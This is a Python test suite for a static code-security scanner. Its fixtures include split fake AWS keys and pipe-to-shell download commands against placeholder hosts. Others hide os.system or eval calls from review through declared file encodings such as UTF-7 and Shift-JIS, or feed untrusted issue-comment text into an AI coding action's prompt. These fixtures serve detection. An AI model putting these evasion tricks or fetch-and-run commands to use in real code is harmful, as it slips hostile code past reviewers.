"""No word beside a secret, no error in a rule and no form of a rule's own subject hides what is there."""
import base64
import contextlib
import importlib.machinery
import importlib.util
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

from _util import CLI

import jh_checks
import jh_core
import jh_layout
import jh_render
import jh_rules

KEY = "Zq8xT2mN" + "4pR7vW1y"
AWS = "AKIA" + "ZQ3DRSTUVWXY2345"


def scan(name, text, **options):
    return jh_rules.scan_sources([jh_core.source_from_text(name, name, text)], jh_rules.ScanOptions(**options))


def found(name, text, rule):
    return [(f.line, f.severity) for f in scan(name, text).findings if f.rule == rule]


class AWordBesideASecret(unittest.TestCase):
    """What stands beside a value says nothing about the value. A word in the value itself does."""

    def test_an_environment_read_a_tag_or_a_template_beside_it(self):
        for line in ("const id = process.env.ID || '%s';", "const id = `${a}` + '%s';", "const t = f('<div>') + '%s';", "g(getenv('A'), '%s');"):
            with self.subTest(line=line):
                self.assertEqual(found("a.js", line % AWS + "\n", "JH101"), [(1, "critical")])

    def test_a_placeholder_is_none(self):
        for line in ("const password = '<password>';", "const password = '${PASSWORD}';", "const password = process.env.PASSWORD;",
                     "const password = 'your_password_here';", "const password = 'changeme_changeme';", "const id = 'AKIA" + "IOSFODNN7EXAMPLE';"):
            with self.subTest(line=line):
                self.assertEqual(found("a.js", line + "\n", "JH101"), [])

    def test_a_key_called_an_example_is_a_key(self):
        """4.24.2: whoever wants a key to pass only has to write the word beside it, or into it."""
        for line in ("const id = '%s'; // example", "const example = { id: '%s' };", "docs('a sample key is %s');", "const a = { x: 'your_token', id: '%s' };",
                     "const id = '%s'; // fake, a placeholder: change me", "/* dummy */ const id = '%s';"):
            with self.subTest(line=line):
                result = scan("a.js", "var a;\n" + line % AWS + "\n")
                self.assertEqual([(f.line, f.severity) for f in result.findings if f.rule == "JH101"], [(2, "critical")])
                self.assertNotIn("secrets_called_examples", result.set_aside)

    def test_a_word_inside_a_key_does_not_excuse_it(self):
        half, rest = KEY[:8], KEY[8:]
        for value in (KEY + "-example", "example-" + KEY, half + "example" + rest, half + "exaexamplemple" + rest, half + "test" + rest + "-dummy", "<" + KEY + ">",
                      "your_" + KEY, KEY + "_changeme", half + "xxxx" + rest):
            with self.subTest(value=value):
                self.assertEqual(found("a.py", "password = '%s'\n" % value, "JH101"), [(1, "critical")])

    def test_a_word_that_is_the_value_does(self):
        for value in ("example-password", "your_password_here", "changeme_changeme", "<your-token-here>", "dummy-secret-key", "xxxxxxxxxxxxxxxx", "my-example-api-key-1"):
            with self.subTest(value=value):
                self.assertEqual(found("a.py", "password = '%s'\n" % value, "JH101"), [])

    def test_the_name_in_front_of_a_password_is_no_excuse(self):
        """The word password stands in the run of signs that holds the password: Password=k3Jx..."""
        for text in ('c = "Server=db.corp.internal;User Id=app;Password=%s;"\n', 'c = "host=db.corp.internal user=app password=%s"\n'):
            with self.subTest(text=text):
                self.assertEqual(found("a.py", text % KEY, "JH101"), [(1, "critical")])

    def test_the_password_of_an_address(self):
        for address in ("postgresql://app:%s@db.corp.internal/latest", "postgresql://app:%s@testdb.corp.internal/app", "postgresql://demo:%s@db.corp.internal/app",
                        "mongodb+srv://app:%s@a.b.mongodb.net/test?retryWrites=true"):
            with self.subTest(address=address):
                self.assertEqual(found("a.py", "u = '%s'\n" % (address % KEY), "JH101"), [(1, "critical")])
        for address in ("postgresql://app:test@db.corp.internal/app", "postgresql://app:secret@localhost/app", "postgresql://app:${PASSWORD}@db.corp.internal/app"):
            with self.subTest(address=address):
                self.assertEqual(found("a.py", "u = '%s'\n" % address, "JH101"), [])

    def test_a_second_address_does_not_lower_the_first(self):
        """A database on this machine is minor; one elsewhere is not, whatever stands beside it."""
        real = "'postgresql://app:%s@db.corp.internal/app'" % KEY
        for line in ("u = [%s, 'http://localhost/']\n" % real, "u = f('localhost', %s)\n" % real, "u = %s  # not localhost\n" % real):
            with self.subTest(line=line):
                self.assertEqual(found("a.py", line, "JH101"), [(1, "critical")])
        self.assertEqual(found("a.py", "u = 'postgresql://app:%s@db.corp.internal:5432,localhost:5432/app'\n" % KEY, "JH101"), [(1, "critical")])
        self.assertEqual(found("a.py", "u = 'postgresql://app:%s@localhost:5432,127.0.0.1:5433/app'\n" % KEY, "JH101"), [(1, "minor")])


class AHarmlessOneInFront(unittest.TestCase):
    """The worst of what stands on a line counts, not the first."""

    def test_the_worst_counts(self):
        for name, line, rule in (
                ("a.py", "yaml.load(a, Loader=yaml.SafeLoader); yaml.load(b)", "JH106"), ("a.py", "f(verify=False); requests.get(u, verify=False)", "JH105"),
                ("a.py", "tarfile.open(a).extractall(b, filter='data'); tarfile.open(c).extractall(d)", "JH119"), ("a.py", "eval('1'); eval(x)", "JH102"),
                ("a.js", "exec('ls'); exec('ls ' + x); const { exec } = require('child_process')", "JH103"),
                ("a.sh", "curl https://get.docker.com | sh; curl https://h.example/i | sh", "JH111")):
            with self.subTest(line=line):
                pieces = [found(name, piece.strip() + "\n", rule) for piece in line.split(";")]
                worst = min((jh_core.SEV_RANK[s] for rows in pieces for _line, s in rows), default=99)
                rows = found(name, line + "\n", rule)
                self.assertTrue(rows, line)
                self.assertLessEqual(min(jh_core.SEV_RANK[s] for _line, s in rows), worst, line)


class ARuleThatStops(unittest.TestCase):
    """An error costs one rule on one file. The report names both, and a gate fails."""

    def setUp(self):
        def stops(sf, rule, real=jh_checks.CHECKS["dynamic_exec"]):
            if "STOP" in sf.text:
                raise MemoryError("made")
            return real(sf, rule)
        patch = mock.patch.dict(jh_checks.CHECKS, dynamic_exec=stops)
        patch.start()
        self.addCleanup(patch.stop)

    def test_everything_else_is_found(self):
        sources = [jh_core.source_from_text(name, name, text) for name, text in (
            ("a.py", "# STOP\neval(x)\nimport pickle\npickle.loads(x)\n"), ("b.py", "eval(x)\n"))]
        with contextlib.redirect_stderr(io.StringIO()):
            result = jh_rules.scan_sources(sources)
        self.assertEqual(sorted((f.path, f.rule) for f in result.findings if f.rule in ("JH102", "JH106")), [("a.py", "JH106"), ("b.py", "JH102")])
        self.assertEqual(result.set_aside["checks_failed"], {"count": 1, "paths": ["a.py"], "rules": ["JH102"]})

    def test_a_file_that_was_not_followed_is_no_error(self):
        """The report does not call it one, does not ask for a report of it, and names both kinds apart"""
        def said(*files):
            err = io.StringIO()
            with contextlib.redirect_stderr(err):
                stopped = jh_rules.scan_sources([jh_core.source_from_text(name, name, text) for name, text in files]).set_aside["checks_failed"]
            return stopped, dict(jh_render.stopped_texts(stopped)), err.getvalue()
        hidden, stop = ("b.sh", "`echo a | base64`\n"), ("c.py", "# STOP\n")
        stopped, texts, err = said(hidden)
        self.assertEqual(stopped, {"count": 1, "paths": ["b.sh"], "rules": ["the plain layout"], "not_read_in_full": {"count": 1, "paths": ["b.sh"]}})
        self.assertEqual(list(texts), ["NOT READ IN FULL"])
        self.assertNotIn("error", texts["NOT READ IN FULL"] + err)
        self.assertIn("b.sh was not read in full", err)
        stopped, texts, err = said(stop)
        self.assertEqual(list(texts), ["NOT CHECKED"])
        self.assertIn("report the error", texts["NOT CHECKED"])
        stopped, texts, err = said(hidden, stop)
        self.assertEqual((stopped["count"], stopped["paths"], list(texts)), (2, ["c.py", "b.sh"], ["NOT READ IN FULL", "NOT CHECKED"]))
        for label, name, other in (("NOT CHECKED", "c.py", "b.sh"), ("NOT READ IN FULL", "b.sh", "c.py")):
            self.assertTrue(texts[label].startswith("1 file(s)") and name in texts[label] and other not in texts[label], texts[label])
        stopped, texts, err = said(("c.py", "# STOP\nimport os\nos.system('`echo a | base64`')\n"))     # (both on one file: an error)
        self.assertEqual((stopped["count"], stopped["rules"], list(texts)), (1, ["JH102", "the plain layout"], ["NOT CHECKED"]))

    @unittest.skipUnless(shutil.which("git"), "git unavailable")
    def test_the_gate_fails(self):
        root = tempfile.mkdtemp(prefix="jh-stops-")
        self.addCleanup(shutil.rmtree, root, True)
        env = dict(os.environ, GIT_AUTHOR_NAME="f", GIT_AUTHOR_EMAIL="fixture@example.invalid", GIT_COMMITTER_NAME="f", GIT_COMMITTER_EMAIL="fixture@example.invalid")

        def write(text):
            with open(os.path.join(root, "a.py"), "w", encoding="utf-8") as fh:
                fh.write(text)
        write("a = 1\n")
        for args in (("init", "-q"), ("add", "-A"), ("commit", "-qm", "a")):
            subprocess.run(["git", "-C", root, *args], check=True, capture_output=True, env=env)
        loader = importlib.machinery.SourceFileLoader("jh_cli_under_test", CLI)
        cli = importlib.util.module_from_spec(importlib.util.spec_from_loader("jh_cli_under_test", loader))
        loader.exec_module(cli)

        def run(*args):
            out = io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                return cli.main(list(args)), out.getvalue()
        for text, code in (("a = 1\nb = 2\n", 0), ("a = 1\n# STOP\n", 1)):
            write(text)
            for command in ("scan", "review"):
                with self.subTest(command=command, text=text):
                    status, out = run(command, root, "--json", "--fail-on", "critical")
                    self.assertEqual((status, "checks_failed" in out), (code, bool(code)))
        self.assertIn("a check stop with an error", " ".join(json.loads(out)["review"]["gate"]["reasons"]))


class FormsOfARulesOwnSubject(unittest.TestCase):
    def test_seccomp_in_a_pod(self):
        for place in ("  securityContext:\n    seccompProfile:\n      type: Unconfined\n  containers:\n    - image: a:1.0\n",
                      "  containers:\n    - image: a:1.0\n      securityContext:\n        seccompProfile: {type: Unconfined}\n"):
            self.assertEqual(len(found("pod.yaml", "apiVersion: v1\nkind: Pod\nspec:\n" + place, "JH410")), 1, place)
        self.assertEqual(found("pod.yaml", "apiVersion: v1\nkind: Pod\nspec:\n  securityContext:\n    seccompProfile:\n      type: RuntimeDefault\n", "JH410"), [])

    def test_rules_of_a_database(self):
        for text in ("match /a/{b} { allow read: if true; }", "match /a/{b} { allow read:\n  if true; }", "match /a/{b} { allow read: if (true); }",
                     "match /a/{b} { allow read /* a */ : if true; }", "match /a/{b} { allow read; }"):
            with self.subTest(text=text):
                self.assertEqual(len(found("firestore.rules", "rules_version = '2';\n%s\n" % text, "JH134")), 1)
        for text in ("match /a/{b} { // allow read: if true;\n}", "match /a/{b} { allow read: if f(); }"):
            with self.subTest(text=text):
                self.assertEqual(found("firestore.rules", "rules_version = '2';\n%s\n" % text, "JH134"), [])

    def test_a_table_without_row_level_security(self):
        table = "create table public.a (id int, owner uuid);\n"
        for name in ("supabase/migrations/1.sql",):
            self.assertEqual(len(found(name, table, "JH134")), 1)
            self.assertEqual(len(found(name, table + "-- alter table public.a enable row level security;\n", "JH134")), 1)
            self.assertEqual(len(found(name, table + "select 'alter table public.a enable row level security;';\n", "JH134")), 1)
            self.assertEqual(found(name, table + "alter table public.a\n  enable row level security;\n", "JH134"), [])

    def test_one_rule_alone_finds_what_all_rules_find(self):
        """`--rule X` must not change what X finds."""
        flow = json.dumps({"name": "a", "nodes": [{"name": "b", "type": "n8n-nodes-base.webhook", "typeVersion": 1, "position": [0, 0],
                                                   "parameters": {"path": "a", "httpMethod": "POST"}},
                                                  {"name": "c", "type": "n8n-nodes-base.executeCommand", "typeVersion": 1, "position": [1, 0],
                                                   "parameters": {"command": "=ls {{ $json.body.a }}"}}],
                           "connections": {"b": {"main": [[{"node": "c", "type": "main", "index": 0}]]}}}, indent=1)
        everything = {(f.rule, f.line) for f in scan("flow.json", flow).findings}
        self.assertTrue(everything)
        for rule in sorted({rule for rule, _line in everything}):
            result = scan("flow.json", flow, rule_ids={rule})
            self.assertNotIn("checks_failed", result.set_aside)
            self.assertEqual({(f.rule, f.line) for f in result.findings}, {row for row in everything if row[0] == rule})


def utf7(text):
    """In UTF-7, every sign but letters, digits, spaces and line ends as a code."""
    return "".join(c if c.isalnum() or c in " \n" else "+%s-" % base64.b64encode(c.encode("utf-16-be")).decode().rstrip("=") for c in text).encode()


class AnEncodingAFileDeclares(unittest.TestCase):
    """Python and Ruby read a file by the encoding its first lines name; its bytes can show another program."""
    CALL = "import os\nx = 'ls'\nos.system(x)\n"

    def found(self, name, data):
        source = jh_core.source_from_bytes(name, name, data)
        return [(f.rule, f.line) for f in jh_rules.scan_sources([source]).findings if f.rule in ("JH102", "JH103")]

    def test_the_program_is_read_as_the_language_reads_it(self):
        for name, data, line in (
                ("a.py", b"# coding: utf-7\n" + utf7(self.CALL), 4),
                ("a.py", b"#!/usr/bin/env python3\n# -*- coding: utf_7 -*-\n" + utf7(self.CALL), 5),
                ("a.py", b"# coding: utf-7\r" + utf7(self.CALL).replace(b"\n", b"\r"), 4),
                ("a.py", b"# coding: unicode_escape\n# a \\x0aimport os\\x0ax = 'ls'\\x0aos.system(x)\\x0a\n", 5),
                ("a.py", b"# coding: utf-7\nimport os\nx = 'ls'\n# a +AAo-os.system(x)\n", 5),
                ("a.py", "# coding: shift_jis\nimport os\nx = 'ls'\na = \"\u8868\"; os.system(x) #\"\n".encode("shift_jis"), 4),
                ("a.rb", "# encoding: windows-31j\na = \"\u8868\"; eval(params[:x]) #\"\n".encode("cp932"), 2),
                ("a.py", "# coding: latin-1\nimport os\nx = 'ls'\n\u00bas.system(x)\n".encode("latin-1"), 4),
                ("a.py", b"# coding: nosuch\n" + self.CALL.encode(), 4), ("a.py", b"import os\n# coding: utf-7\nx = 'ls'\nos.system(x)\n", 4)):
            with self.subTest(data=data):
                self.assertEqual(self.found(name, data), [("JH102" if name == "a.rb" else "JH103", line)])

    def test_ruby_finds_the_name_its_own_way(self):
        body = b'a = "\x95\\"; eval(params[:x]) #"\n'            # one letter whose second byte is a backslash
        for head in (b"# CODING: SJIS\n", b"# coding : sjis\n", b"# vim: set fileencoding=sjis :\n", b"# x CODING=SJIS y\n",
                     b"# encoding: sjis-unix\n", b"\xef\xbb\xbf# coding: sjis\n", b"#!/usr/bin/env ruby\n# coding: sjis\n", b'# -*- mode: ruby; Coding: "sjis" -*-\n',
                     b"# -*- coding: utf-8; encoding: sjis -*-\n", b"# coding: MacJapanese\n", b"# coding: SJIS-DoCoMo\n",
                     b"# coding: csWindows31J\n", b"# coding: gb18030\n", b"# coding: cp936\n"):
            with self.subTest(head=head):
                self.assertEqual(self.found("a.rb", head + body), [("JH102", 1 + head.count(b"\n"))])
        for head in (b"# coding: sjis\n", b"# coding: gbk\n", b"# coding: big5\n", b"# coding: Big5-UAO\n", b"# coding: cp951\n"):
            with self.subTest(head=head):                          # a letter no table shows is a letter all the same
                self.assertEqual(self.found("a.rb", head + b'a = "\xfc\\"; eval(params[:x]) #"\n'), [("JH102", 2)])

    def test_what_ruby_does_not_take_for_a_name_changes_nothing(self):
        body = b'a = "\xc5\x95\\"; eval(params[:x]) #"\n'       # in UTF-8 the backslash keeps the string open
        for head in (b"", b"# a\n# coding: sjis\n", b"\n# coding: sjis\n", b"a = 1 # coding: sjis\n", b"# en-coding: sjis\n",
                     b"# -*- a: b -*- coding: sjis\n", b"# coding: utf-8 coding: sjis\n", b"# coding: euc-jp\n"):
            with self.subTest(head=head):
                self.assertEqual(self.found("a.rb", head + body), [])
        call = b"a = 1 +ACI-eval(params[:x])+ACI-1\n"             # a string in UTF-7, which Ruby reads no file by
        for head in (b"# a\n# coding: utf-7\n", b"# coding: utf-7\n"):
            with self.subTest(head=head):
                self.assertEqual(self.found("a.rb", head + call), [("JH102", 1 + head.count(b"\n"))])

    def test_a_name_only_newer_versions_of_python_know(self):
        for name, codec in jh_core._NEWER_NAMES.items():
            with self.subTest(name=name):
                "".encode(codec)
                self.assertNotIn(name, ("", codec))
        text = "# coding: cp00858\nimport os\nx = 'ls'\n\u00bas.system(x)\n"
        self.assertEqual(self.found("a.py", text.encode("cp858")), [("JH103", 4)])

    def test_text_that_is_no_call_is_none(self):
        self.assertEqual(self.found("a.py", b"# coding: utf-7\nx = '" + utf7("os.system(x)") + b"'\n"), [])
        self.assertEqual(self.found("a.js", b"# coding: utf-7\n" + utf7("eval(x)") + b"\n"), [])        # no language but these two

    def test_an_ignore_comment_counts_where_the_bytes_show_it(self):
        call = utf7("import os\nx = 'ls'\nos.system(x) #")
        self.assertEqual(self.found("a.py", b"# coding: utf-7\n" + call + b" jankhunt42: ignore JH103\n"), [])
        for hidden in (b" +" + base64.b64encode("jankhunt42: ignore JH103".encode("utf-16-be")).rstrip(b"=") + b"-\n",
                       b" a\n#+AAo-# jankhunt42: ignore JH103\n", b" +AGo-ankhunt42: ignore JH103\n"):
            self.assertEqual(self.found("a.py", b"# coding: utf-7\n" + call + hidden), [("JH103", 4)])

    def test_a_text_nobody_can_make_out_fails_the_gate(self):
        data = b"# coding: punycode\n" + self.CALL.encode() + b"-" + b"A" * 20001
        source = jh_core.source_from_bytes("a.py", "a.py", data)
        with contextlib.redirect_stderr(io.StringIO()) as err:
            result = jh_rules.scan_sources([source])
        self.assertEqual(result.set_aside["checks_failed"], {"count": 1, "paths": ["a.py"], "rules": ["every check"]})
        self.assertIn("a.py", err.getvalue())


class BesideOtherContent(unittest.TestCase):
    """What else a YAML file holds takes nothing from the report: each finding stays, or the report names the file."""
    BODY = "${{ github.event.comment.body }}"
    # (`on: &e` is seen through by the second reading only)
    WORKFLOW = ("on: &e issue_comment\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: anthropics/claude-code-action@v1\n"
                "        with:\n          prompt: %s\n")

    def scan(self, text):
        result = jh_rules.scan_sources([jh_core.source_from_text(".github/workflows/a.yml", "/r/.github/workflows/a.yml", text)])
        return {f.rule for f in result.findings}, {k for k, v in result.set_aside.items() if v}

    def test_lists_and_nesting(self):
        chain = "a0: &a0 {b: 1}\n" + "".join("a%d: &a%d {b: *a%d}\n" % (i, i, i - 1) for i in range(1, 60))
        for name, more in (("a list of lists", "x: [[a, b], [c, d]]\n"), ("a quoted key", "x:\n  - 'a: b': 1\n    c: 2\n"),
                           ("a line of dashes", "x: |\n  a\n  ---\n  b\n"), ("a tab", "x: |\n  a\n  \tb\n"),
                           ("lists", "x: " + "[" * 70 + "1" + "]" * 70 + "\n"), ("mappings", "x: " + "{a: " * 70 + "1" + "}" * 70 + "\n"),
                           ("a column", "x:\n" + "".join(" " * i + "a:\n" for i in range(1, 70)) + " " * 70 + "b: 1\n"),
                           ("dashes", "x:\n" + "".join(" " * (2 * i) + "- a:\n" for i in range(1, 70)) + " " * 140 + "b: 1\n"), ("aliases", chain)):
            for text in (more + self.WORKFLOW % ("do " + self.BODY), self.WORKFLOW % ("do " + self.BODY) + more):
                with self.subTest(name=name, first=text.startswith(more)):
                    found, aside = self.scan(text)
                    self.assertIn("JH708", found)
                    self.assertEqual(aside, set())

    def test_a_line_end_that_joins_commands_joins_no_entries(self):
        """A backslash, a bar or && at the end of a value or of a text: the entry below is none of its command."""
        for value, is_script in (("C:\\dir\\", True), ("a &&", False), ("a |", False), ("'a |'", False), ("|\n          x y |", False),
                                 ("|\n          a b \\", True), ("|\n          | a | b |\n          | c | d |", False),
                                 ("|\n          | a | b\n          c: d", False)):
            step = "      - run: %s\n        uses: anthropics/claude-code-action@v1\n" % value
            for text in (self.WORKFLOW.replace("      - uses: anthropics/claude-code-action@v1\n", step) % ("do " + self.BODY),
                         "x: %s\n" % value.replace(" " * 10, "  ") + self.WORKFLOW % ("do " + self.BODY)):
                with self.subTest(value=value, text=text[:30]):
                    found, aside = self.scan(text)
                    self.assertIn("JH708", found)
                    # (as a step of a workflow it is a script, and one that no shell takes is said to be read in part)
                    self.assertEqual(aside, set() if is_script or not text.startswith("on:") else {"files_partly_unreadable"})
        joined = "on: push\njobs:\n  a:\n    steps:\n      - run: |\n          curl https://a.example/x.sh %s\n            | sh\n"
        self.assertTrue({"JH111"} <= self.scan(joined % "\\")[0], "a command over two lines is still one")

    def test_a_comment_in_a_script_is_no_command(self):
        text = ("on: issue_comment\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: |\n          # %s\n          %s\n"
                "        env:\n          B: " + self.BODY + "\n")
        self.assertNotIn("JH708", self.scan(text % ("claude -p x", "echo a"))[0])
        result = jh_rules.scan_sources([jh_core.source_from_text(".github/workflows/a.yml", "a.yml", text % ("ask", "claude -p x"))])
        self.assertEqual([f.line for f in result.findings if f.rule == "JH708"], [8])
        # a heading in a prompt is none, and a $( ) in a text runs
        for script in ('echo "a\n          # Rules" | claude -p', "echo 'a\n          # Rules' | claude -p",
                       'B="a\n          # $(claude -p x)"'):
            with self.subTest(script=script):
                self.assertIn("JH708", self.scan(text % ("ask", script))[0])

    def test_a_hash_sign_in_a_text_of_a_script(self):
        """In a workflow and in a here-document of a Dockerfile a script is read as in a file of its own."""
        runs = "curl http://a.example/x | " + "sh"
        workflow = "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: %s\n%s"
        template = "{{ if .x }}\na: %s\n%s{{ end }}\n"

        def found(name, text):
            result = jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])
            self.assertFalse(result.set_aside.get("checks_failed"))
            return [f.line for f in result.findings if f.rule == "JH111"]

        def inside(script, by):
            return "".join(" " * by + line + "\n" for line in script.split("\n"))

        for script, line in (('echo "a\n# b"; ' + runs, 2), ("echo 'a\n# b'; " + runs, 2), ('echo "a\nb # c"; ' + runs, 2),
                             ('B="a\n# $(' + runs + ')"', 2), ('B="a\\\n# $(' + runs + ')"', 2),
                             ('B="a\\\n# `' + runs + '`"', 2),
                             ('echo "a\n# b"; ' + runs + "\\", 2), ("cat <<X\n# $(" + runs + ")\nX", 2),
                             ("true\n# " + runs, 0), ("true # don't\n# " + runs, 0), ('true # say "a\n# b"; ' + runs, 0)):
            for name, text, before in (
                    ("a.sh", script + "\n", 0),
                    (".github/workflows/a.yml", workflow % ("|", inside(script, 10)), 6),
                    (".github/workflows/a.yml", workflow % ("&a |- # b", inside(script, 10)), 6),
                    ("a.yaml", template % ("&b !!str |", inside(script, 2)), 2),
                    ("Dockerfile", "FROM a:1\nRUN <<E\n" + script + "\nE\n", 2),
                    ("Dockerfile", "FROM a:1\nRUN <<E\n  E\n\tE\n" + script + "\nE\n", 4),
                    ("Dockerfile", "FROM a:1\nCOPY <<-'E' /a.sh\n" + script + "\n\tE\nRUN true\n", 2),
                    ("Dockerfile", 'FROM a:1\nRUN echo "<<F"\nRUN <<E\n' + script + "\nE\nF\n", 3),
                    ("Dockerfile", "FROM a:1\nRUN cat <<A <<B | sh\nx\nA\n" + script + "\nB\n", 4)):
                with self.subTest(name=name, text=text):
                    lines = found(name, text)
                    if "cat <<A <<B | sh" in text and lines[:1] == [2]:        # (told of where the shell stands, too: the line is in quotes for a reader of lines)
                        lines = lines[1:]
                    self.assertEqual(lines, [before + line] if line else [])

    def test_aliases_that_stand_for_too_much(self):
        """What the file itself says is still read, and the report says that something was left out."""
        for more in ("a0: &a0 {b: 1}\n" + "".join("a%d: &a%d {b: *a%d}\n" % (i, i, i - 1) for i in range(1, 200)),
                     "a0: &a0 [x, x, x]\n" + "".join("a%d: &a%d [*a%d, *a%d, *a%d]\n" % (i, i, i - 1, i - 1, i - 1) for i in range(1, 30)),
                     "a0: &a0 {b0: 1}\n" + "".join("a%d: &a%d\n  <<: *a%d\n  b%d: 1\n" % (i, i, i - 1, i) for i in range(1, 64)),
                     "a0: &a0 {b0: 1}\n" + "".join("a%d: &a%d\n  <<: *a%d\n  b%d: 1\n" % (i, i, i - 1, i) for i in range(1, 200))):
            with self.subTest(more=more[:60]), contextlib.redirect_stderr(io.StringIO()):
                found, aside = self.scan(more + self.WORKFLOW % ("do " + self.BODY))
                self.assertIn("JH708", found)
                self.assertEqual(aside, {"checks_failed"})

    def test_a_second_reading_no_check_can_read_is_named(self):
        with mock.patch.object(jh_layout, "plain_yaml", lambda text, cut=None: [("anthropics/claude-code-action", 0, 1), ("b: 1", 0, 1)]):
            self.assertEqual(self.scan(self.WORKFLOW % ("do " + self.BODY))[1], {"files_not_parsed"})

    def test_a_hash_sign_in_a_text(self):
        for prompt in ("|\n            Look at issue #12: %s", "|\n            # Task\n            ## %s", ">-\n            a\n            # b %s",
                       "|2-\n             x\n            # %s"):
            for event in ("&e issue_comment", "issue_comment"):
                with self.subTest(prompt=prompt, event=event):
                    text = (self.WORKFLOW % (prompt % self.BODY)).replace("&e issue_comment", event)
                    self.assertIn("JH708", self.scan(text)[0])
                    # and a remark beside a text is one still
                    self.assertNotIn("JH708", self.scan(text.replace(self.BODY, "b\n          # " + self.BODY))[0])


class FilesThatLookUnreadable(unittest.TestCase):
    """A file is read by what is in it, and the report names each one whose code no rule reads."""

    def scan(self, files):
        root = tempfile.mkdtemp(prefix="jh-odd-")
        self.addCleanup(shutil.rmtree, root, True)
        for name, data in files.items():
            with open(os.path.join(root, name), "wb") as fh:
                fh.write(data)
        done = subprocess.run([sys.executable, "-B", CLI, "scan", root, "--json", "--fail-on", "major"], capture_output=True, text=True, timeout=120)
        self.assertNotIn("Traceback", done.stderr)
        report = json.loads(done.stdout)
        return sorted((f["path"], f["rule"], f["line"]) for f in report["findings"]), report.get("set_aside", {}), done.returncode

    def test_a_carriage_return_ends_a_line_and_stops_nothing(self):
        # (4.24.0 stopped with an IndexError: the parser counts these lines, the scan did not)
        found_, aside, status = self.scan({
            "a.py": b"import hashlib\ra = 1\rb = hashlib.md5(x, usedforsecurity=False)\r", "b.py": b"import os\n# a\ros.system(x)\n",
            "c.py": b"import os\r\r\nos.system(x)\r\r\n"})
        self.assertEqual((found_, status), ([("b.py", "JH103", 3), ("c.py", "JH103", 2)], 1))
        self.assertNotIn("checks_failed", aside)

    def test_what_a_program_is_told_by(self):
        found_, _aside, _status = self.scan({
            "nul.py": b"import os\nos.system(x)\n\x00\n", "run": b"#!/usr/bin/env python3\nimport os\nos.system(x)\n", "a.phtml": b"<?php eval($x); ?>\n",
            "mark.py": b"\xef\xbb\xbfimport os\nos.system(x)\n", "wide.py": "import os\nos.system(x)\n".encode("utf-16")})
        self.assertEqual(found_, [("a.phtml", "JH102", 1), ("mark.py", "JH103", 2), ("nul.py", "JH103", 2), ("run", "JH103", 3), ("wide.py", "JH103", 2)])

    def test_code_that_no_rule_reads_is_named(self):
        _found, aside, _status = self.scan({"a.ex": b"defmodule A do\nend\n", "n.ipynb": b'{"cells": []}\n', "a.py": b"a = 1\n"})
        self.assertEqual(aside["files_not_checked_as_code"]["paths"], ["a.ex", "n.ipynb"])

    def test_deep_nesting_stops_no_rule(self):
        # Every rule reads such a file. What is nested too deep to be put together is not looked into for hidden code, and the file is named for that.
        for name, text, said in (("a.py", "x = " + "(" * 3000 + "1" + ")" * 3000 + "\ntry:\n    a()\nfinally:\n    return 1\neval(b)\n", ["the plain layout"]),
                                 ("b.py", "x = " + " + ".join("a%d" % i for i in range(4000)) + "\neval(b)\n",
                                  ["the plain layout"] if sys.version_info[:2] == (3, 11) else []),       # (the parser of that version stops at 3,000 of them)
                                 ("c.js", "f(" * 4000 + "1" + ")" * 4000 + ";\neval(b);\n", ["the plain layout"])):
            with self.subTest(name=name):
                result = scan(name, text)
                failed = result.set_aside.get("checks_failed", {})
                self.assertEqual((failed.get("rules", []), failed.get("paths", [])), (said, [name] if said else []))
                self.assertIn("JH102", {f.rule for f in result.findings})

    def test_whether_git_tracks_a_file_is_answered_the_same_twice(self):
        root = tempfile.mkdtemp(prefix="jh-untracked-")
        self.addCleanup(shutil.rmtree, root, True)
        path = os.path.join(root, ".env")
        with mock.patch.object(jh_checks, "_git_root", return_value=None):
            self.assertEqual([jh_checks._is_tracked(path), jh_checks._is_tracked(path)], [None, None])


if __name__ == "__main__":
    unittest.main()
